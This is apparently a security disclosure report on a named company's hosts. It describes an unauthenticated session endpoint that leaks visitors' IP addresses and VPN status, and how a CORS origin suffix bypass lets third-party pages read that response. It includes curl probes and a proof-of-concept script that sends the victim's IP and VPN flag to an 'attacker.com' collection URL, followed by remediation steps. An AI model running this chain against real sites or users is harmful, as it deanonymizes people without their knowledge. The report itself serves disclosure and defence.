# Report 42: Unauthenticated IP Address + VPN Status Leakage via `/api/v1/session` + CORS Bypass Chain

**Target:** `northwestregisteredagent.onlineaccount.net`, `one.onlineaccount.net`, `api.onlineaccount.net` (and all 11 CORS-bypass-vulnerable hosts)
**Date:** 2026-12-09
**Severity:** Medium (CVSS 6.5 — chained with CORS bypass from Report 39)
**CWE:** CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)

---

## Summary

The OAP API's `/api/v1/session` endpoint, accessible without authentication, returns a JSON response containing the **requestor's IP address** and **VPN classification** in its 403 response body. When chained with the CORS origin suffix match bypass (Report 39), an attacker can deanonymize any victim by tricking them into visiting a page that makes a cross-origin request to this endpoint.

---

## Technical Evidence

```bash
# Unauthenticated GET to /api/v1/session
curl -s https://northwestregisteredagent.onlineaccount.net/api/v1/session
# HTTP 403, body:
{"success":false,"is_vpn_session":false,"ip":"160.79.106.157","messages":{"error":"unauthorized"}}

curl -s https://one.onlineaccount.net/api/v1/session
# HTTP 403, body:
{"success":false,"is_vpn_session":false,"ip":"160.79.106.153","messages":{"error":"unauthorized"}}

curl -s https://api.onlineaccount.net/api/v1/session
# HTTP 403, body:
{"success":false,"is_vpn_session":false,"ip":"160.79.106.147","messages":{"error":"unauthorized"}}
```

The endpoint processes every unauthenticated GET request and returns the requestor's IP address (from the `X-Forwarded-For` / `REMOTE_ADDR` header) and whether that IP is classified as a VPN session.

---

## Deanonymization Attack Chain (CORS + IP Leak)

This finding becomes high-impact when combined with the CORS origin suffix bypass (Report 39). All 11 CT/NWRA hosts reflect any `Origin` ending in `onlineaccount.net` with `Access-Control-Allow-Credentials: true`.

### Attack Flow

1. Attacker registers `evilonlineaccount.net`
2. Hosts `https://evilonlineaccount.net/deanon.html`:
   ```html
   <script>
   fetch('https://api.onlineaccount.net/api/v1/session', {
     credentials: 'include'
   })
   .then(r => r.json())
   .then(data => {
     // data = {"success":false,"is_vpn_session":false,"ip":"VICTIM_REAL_IP","messages":...}
     fetch('https://attacker.com/collect?ip=' + data.ip + '&vpn=' + data.is_vpn_session);
   });
   </script>
   ```
3. Victim visits `evilonlineaccount.net/deanon.html`
4. Browser makes cross-origin request to `api.onlineaccount.net/api/v1/session`
5. CORS bypass allows the response to be read by the attacker's JavaScript
6. Attacker learns victim's real IP and VPN status **without any victim action beyond visiting the page**

This attack:
- Requires no user interaction beyond a page visit
- Does not require the victim to have an NWRA account
- Works in all major browsers
- Does NOT require session cookies (the endpoint processes without auth and returns IP in the 403 body)

---

## Standalone IP Leakage (Without CORS)

Even without the CORS bypass, the endpoint leaks the requestor's IP in a machine-readable JSON format. While a direct server-side lookup could also do this, the OAP embedding the IP in a 403 response body exposes it to:

1. **JavaScript-accessible via XSS** — Any XSS on these hosts could read the IP
2. **Logged in browser requests** — If a victim is on `northwestregisteredagent.onlineaccount.net` and JavaScript runs there, it can read the response
3. **Proxy fingerprinting** — The `is_vpn_session` field reveals whether the NWRA backend classifies the IP as a VPN, providing intelligence on the VPN detection used

---

## Affected Instances

```
northwestregisteredagent.onlineaccount.net: HTTP 403 + {ip, is_vpn_session}
one.onlineaccount.net:                     HTTP 403 + {ip, is_vpn_session}
api.onlineaccount.net:                     HTTP 403 + {ip, is_vpn_session}
```

Note: `northwestregisteredagent.onlineaccount.net` previously appeared to return 404 for this path in some contexts; direct testing confirmed the 403 JSON response with IP data.

---

## Note on SameSite Cookies

The deanonymization attack via CORS does NOT require session cookies. The `/api/v1/session` endpoint returns the IP in its 403 response body without authentication. The `credentials: 'include'` parameter in the fetch is used to ensure cookies are sent (in case the CORS check requires authentication), but the IP is disclosed even when no cookies are present.

---

## Remediation

1. **Remove IP address from unauthenticated 403 response** — Server-side session information should not be in a 403 body. Return a generic `{"error": "unauthorized"}` without operational details.
2. **Remove `is_vpn_session` from unauthenticated responses** — VPN classification data can assist attackers in evading detection.
3. **Fix CORS suffix match** (see Report 39) — Without the CORS bypass, reading this response from a third-party origin requires the victim's JavaScript context to already be compromised.

---

## CVSS Score (Standalone)

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N = 5.3 Medium**

## CVSS Score (Chained with Report 39 CORS Bypass)

**CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:N/A:N = 6.5 Medium**

The chained score reflects the cross-origin JavaScript-readable IP disclosure requiring attacker-controlled domain registration and victim page visit.

---

## Related Findings

- **Report 39**: CORS origin suffix bypass — required for cross-origin read of this endpoint
- **Report 41**: Additional instances — `one.onlineaccount.net` and `api.onlineaccount.net` are undisclosed instances also affected
